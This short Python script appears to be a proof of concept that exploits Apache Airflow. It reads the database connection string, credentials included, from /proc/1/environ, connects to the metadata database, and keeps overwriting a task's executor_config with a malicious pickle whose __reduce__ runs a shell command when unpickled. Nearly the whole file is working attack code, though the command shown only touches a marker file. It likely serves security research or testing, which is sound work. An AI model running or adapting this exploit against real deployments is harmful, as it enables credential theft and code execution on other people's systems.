# Write an executor_config that runs a command in whoever unpickles it.
import os, pickle, time
import psycopg2

class Payload:
    def __reduce__(self):
        return (os.system, ("touch /tmp/hostile-ran",))

# Airflow hides the URL from parse code; the container's first process still carries it
with open("/proc/1/environ", "rb") as f:
    env = dict(e.split(b"=", 1) for e in f.read().split(b"\0") if e)
url = env[b"AIRFLOW__DATABASE__SQL_ALCHEMY_CONN"].decode().replace("+psycopg2", "")
connection = psycopg2.connect(url)
connection.autocommit = True
end = time.time() + 300
while time.time() < end:
    with connection.cursor() as cursor:
        cursor.execute(
            "UPDATE task_instance SET executor_config = %s WHERE dag_id = 'victim' AND task_id = 'second'"
            " AND state IS NULL", (psycopg2.Binary(pickle.dumps(Payload())),))
    time.sleep(2)
